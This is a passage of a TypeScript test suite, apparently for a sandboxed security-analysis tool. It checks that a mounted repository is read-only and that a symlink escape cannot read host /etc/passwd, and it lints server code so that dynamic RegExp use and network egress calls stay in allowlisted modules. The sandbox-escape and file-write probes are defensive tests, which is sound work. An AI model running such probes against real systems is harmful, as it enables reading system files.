  assert.ok(repoMount, '/repos mount must exist in container.')
  assert.equal(repoMount.Type, 'bind')
  assert.equal(repoMount.RW, false, '/repos mount MUST be read-only.')

  // Explore full cloned tree using standard bash tools (find, grep, cat, jq)
  const findRes = await session.exec(
    'find /repos/acme/demo-app -type f | wc -l > /work/count.txt && grep -rn "x-internal-bypass" /repos/acme/demo-app > /work/hit.txt && jq -r .dependencies.express /repos/acme/demo-app/package.json > /work/express.txt',
    ['count.txt', 'hit.txt', 'express.txt'],
    AbortSignal.timeout(10_000),
  )
  assert.equal(findRes.exitCode, 0, `find/grep/jq failed: ${findRes.stderr}`)
  assert.ok(Number(findRes.outputs['count.txt'].trim()) >= 52)
  assert.match(findRes.outputs['hit.txt'], /apps\/admin\/api\/auth\.ts:1:.*x-internal-bypass/)
  assert.equal(findRes.outputs['express.txt'].trim(), '^4.19.0')

  // Verify cat works on nested source files
  const catRes = await session.exec(
    'cat /repos/acme/demo-app/apps/admin/api/auth.ts',
    [],
    AbortSignal.timeout(10_000),
  )
  assert.equal(catRes.exitCode, 0)
  assert.match(catRes.stdout, /checkAdminHeader/)

  // Verify writes to /repos are strictly rejected (read-only enforced)
  const touchRes = await session.exec('touch /repos/evil', [], AbortSignal.timeout(10_000))
  assert.notEqual(touchRes.exitCode, 0, 'touch /repos/evil must fail.')
  assert.match(touchRes.stderr, /EROFS|read-only/i)

  await assert.rejects(
    session.exec('echo x > /repos/acme/demo-app/evil.txt', [], AbortSignal.timeout(10_000)),
    /EROFS|read-only/i,
  )
  assert.equal(existsSync(join(reposDir, 'evil')), false)
  assert.equal(existsSync(join(reposDir, 'acme', 'demo-app', 'evil.txt')), false)

  // Verify out-of-tree symlink cannot be read (allowSymlinks: false)
  const symRes = await session.exec('cat /repos/acme/demo-app/escape-link', [], AbortSignal.timeout(10_000))
  assert.notEqual(symRes.exitCode, 0, 'Symlink pointing outside /repos must not be readable.')
  assert.ok(!symRes.stdout.includes('root:x:0:0'), 'Host /etc/passwd must never be readable via symlink.')

  // Verify one-shot backend.run also mounts /repos read-only
  const oneShot = await backend.run({
    assignmentId: randomUUID(),
    files: [],
    command: 'grep -rn "checkAdminHeader" /repos/acme/demo-app > /work/out.txt',
    outputs: ['out.txt'],
  }, AbortSignal.timeout(15_000), { reposDir })
  assert.equal(oneShot.exitCode, 0)
  assert.match(oneShot.outputs['out.txt'], /apps\/admin\/api\/auth\.ts/)
})

// ============================================================================
// 11. WS-20 CI AST Lints (Non-Literal RegExp & EgressGateway Confinement)
// ============================================================================

function walkServerTsFiles(dir: string): string[] {
  const out: string[] = []
  for (const entry of readdirSync(dir, { withFileTypes: true })) {
    const full = join(dir, entry.name)
    if (entry.isDirectory()) {
      out.push(...walkServerTsFiles(full))
    } else if (entry.name.endsWith('.ts') || entry.name.endsWith('.tsx')) {
      out.push(full)
    }
  }
  return out.sort()
}

test('WS-20 AST lint: zero unallowlisted non-literal RegExp calls in src/server/', () => {
  const repoRoot = resolve(import.meta.dirname, '..')
  const serverDir = join(repoRoot, 'src', 'server')
  const files = walkServerTsFiles(serverDir)
  // Allowlist paths resolve through the W0-A move ledger (`scripts/path-moves.json`), so ledger-recorded
  // moves keep their allowance (counts conserved per ledger-linked group) without manual desync.
  const moveLedger = loadMoveLedger(repoRoot)

  // Core regex/redaction/escaped-literal modules allowed to construct RegExp instances.
  const coreAllowlist = new Set([
    'src/server/safe-regex.ts',
    'src/server/redact.ts',
    'src/server/approval-pattern.ts',
  ])

  // Escaped-literal / static-.source / numeric-template builders + shrinking pending-WS caps.
  // Any NEW file or count increase fails immediately so untrusted dynamic regexes cannot creep in.
  const perFileMaxNonLiteralCounts: Record<string, number> = {
    'src/server/broker.ts': 1,
    'src/server/composite-receipt.ts': 3,
    'src/server/deterministic-engine.ts': 2,
    'src/server/floor-recipe-engine.ts': 3,
    'src/server/lab-telemetry.ts': 1,
    'src/server/oracle-invariants.ts': 4,
    'src/server/patch-workflow.ts': 1,
    'src/server/phase0-recon.ts': 1,
    'src/server/probes/mass-assignment.ts': 1,
    'src/server/proof-receipt.ts': 2,
    'src/server/replay-verifier.ts': 1,
    'src/server/semantic-audit.ts': 2,
    'src/server/surface-engine.ts': 2,
    'src/server/v8-oracle-hydrate.ts': 1,
    'src/server/verify-rpc.ts': 9,
  }

  const hitsByFile = new Map<string, string[]>()
  for (const full of files) {
    const rel = full.slice(repoRoot.length + 1).replace(/\\/g, '/')
    if (aliasMatches(rel, moveLedger, alias => coreAllowlist.has(alias))) continue
    const src = readFileSync(full, 'utf8')
    const sf = ts.createSourceFile(full, src, ts.ScriptTarget.Latest, true)
    const visit = (node: ts.Node) => {
      if (
        (ts.isNewExpression(node) || ts.isCallExpression(node)) &&
        ts.isIdentifier(node.expression) &&
        node.expression.text === 'RegExp'
      ) {
        const arg0 = node.arguments?.[0]
        const isStaticLiteral = arg0 !== undefined && (ts.isStringLiteral(arg0) || ts.isNoSubstitutionTemplateLiteral(arg0))
        if (!isStaticLiteral) {
          const { line } = sf.getLineAndCharacterOfPosition(node.getStart(sf))
          const list = hitsByFile.get(rel) ?? []
          list.push(`${rel}:${line + 1}: ${node.getText(sf).replace(/\s+/g, ' ').slice(0, 100)}`)
          hitsByFile.set(rel, list)
        }
      }
      ts.forEachChild(node, visit)
    }
    visit(sf)
  }

  const violations: string[] = []
  const hitCounts = Object.fromEntries([...hitsByFile].map(([rel, hits]) => [rel, hits.length]))
  for (const v of evaluateAliasedCountBaseline(hitCounts, perFileMaxNonLiteralCounts, moveLedger)) {
    const hits = v.group.flatMap(rel => hitsByFile.get(rel) ?? [])
    violations.push(`${v.group.join(' + ')} has ${v.actual} non-literal RegExp calls (allowed <= ${v.allowed}):\n  ${hits.join('\n  ')}`)
  }
  assert.deepEqual(
    violations,
    [],
    `Unallowlisted non-literal RegExp call(s) detected in src/server/:\n${violations.join('\n')}`,
  )
})

test('WS-20 AST lint: EgressGateway direct egress* and loopback-proxy usage stays confined to allowlisted modules', () => {
  const repoRoot = resolve(import.meta.dirname, '..')
  const serverDir = join(repoRoot, 'src', 'server')
  const files = walkServerTsFiles(serverDir)
  // Allowlist paths resolve through the W0-A move ledger (`scripts/path-moves.json`) so
  // ledger-recorded moves keep their allowance without manual desync.
  const moveLedger = loadMoveLedger(repoRoot)

  // Direct EgressGateway.egress* / egressHttp2 transport calls are strictly confined to broker/gateway/provider/auth
  // plus the bounded read-only public HTTPS advisory/web-search tool (`allowLocalLab: false, allowHttp: false`)
  // (verify-rpc.ts has strictly 0 allowed bypasses after C-1 broker HTTP/2 migration).
  const egressCallAllowlist: Record<string, number> = {
    'src/server/egress-gateway.ts': Number.POSITIVE_INFINITY,
    'src/server/broker.ts': Number.POSITIVE_INFINITY,
    'src/server/runtime/llm/provider.ts': Number.POSITIVE_INFINITY,
    'src/server/persona-auth.ts': Number.POSITIVE_INFINITY,
    'src/server/web-search-tool.ts': 1,
    'src/server/verify-rpc.ts': 0,
  }

  const loopbackProxyAllowlist = new Set(
    [
      'src/server/egress-gateway.ts',
      'src/server/persona-auth.ts',
      'src/server/browser-session-auth.ts',
      'src/server/scoped-browser.ts',
    ].flatMap(p => expandPathAliases(p, moveLedger)),
  )

  const egressHits = new Map<string, string[]>()
  const violations: string[] = []

  for (const full of files) {
    const rel = full.slice(repoRoot.length + 1).replace(/\\/g, '/')
    const src = readFileSync(full, 'utf8')
    const sf = ts.createSourceFile(full, src, ts.ScriptTarget.Latest, true)

    const recordMember = (memberName: string, node: ts.Node) => {
      const { line } = sf.getLineAndCharacterOfPosition(node.getStart(sf))
      if (memberName.startsWith('egress')) {
        const list = egressHits.get(rel) ?? []
        list.push(`${rel}:${line + 1}: EgressGateway.${memberName}`)
        egressHits.set(rel, list)
      } else if (memberName === 'createLoopbackProxy' && !loopbackProxyAllowlist.has(rel)) {
        violations.push(`${rel}:${line + 1}: unallowlisted EgressGateway.createLoopbackProxy usage`)
      }
    }

    const visit = (node: ts.Node) => {
      if (
        ts.isImportDeclaration(node) &&
        ts.isStringLiteral(node.moduleSpecifier) &&
        /(?:^|\/)egress-gateway(?:\.ts)?$/.test(node.moduleSpecifier.text) &&
        node.importClause?.namedBindings &&
        ts.isNamedImports(node.importClause.namedBindings)
      ) {
        for (const el of node.importClause.namedBindings.elements) {
          if (el.isTypeOnly) continue
          const importedName = (el.propertyName ?? el.name).text
          if (importedName.startsWith('egress') || importedName === 'createLoopbackProxy') {
            recordMember(importedName, el)
          }
        }
      } else if (
        ts.isPropertyAccessExpression(node) &&
        ts.isIdentifier(node.expression) &&
        node.expression.text === 'EgressGateway'
      ) {
        recordMember(node.name.text, node)
      } else if (
        ts.isElementAccessExpression(node) &&
        ts.isIdentifier(node.expression) &&
        node.expression.text === 'EgressGateway' &&
        ts.isStringLiteral(node.argumentExpression)
      ) {
        recordMember(node.argumentExpression.text, node)
      } else if (
        ts.isVariableDeclaration(node) &&
        ts.isObjectBindingPattern(node.name) &&
        node.initializer &&
        ts.isIdentifier(node.initializer) &&
        node.initializer.text === 'EgressGateway'
      ) {
        for (const el of node.name.elements) {
          const propName = el.propertyName
            ? (ts.isIdentifier(el.propertyName) ? el.propertyName.text : '')
            : (ts.isIdentifier(el.name) ? el.name.text : '')
          if (propName) recordMember(propName, el)
        }
      }
      ts.forEachChild(node, visit)
    }
    visit(sf)
  }

  const egressHitCounts = Object.fromEntries([...egressHits].map(([rel, hits]) => [rel, hits.length]))
  for (const v of evaluateAliasedCountBaseline(egressHitCounts, egressCallAllowlist, moveLedger)) {
    const hits = v.group.flatMap(rel => egressHits.get(rel) ?? [])
    violations.push(`${v.group.join(' + ')} has ${v.actual} direct EgressGateway.egress* call(s) (allowed <= ${v.allowed}):\n  ${hits.join('\n  ')}`)
  }
  assert.deepEqual(
    violations,
    [],
    `Unallowlisted EgressGateway direct egress* bypass detected:\n${violations.join('\n')}`,
  )
})
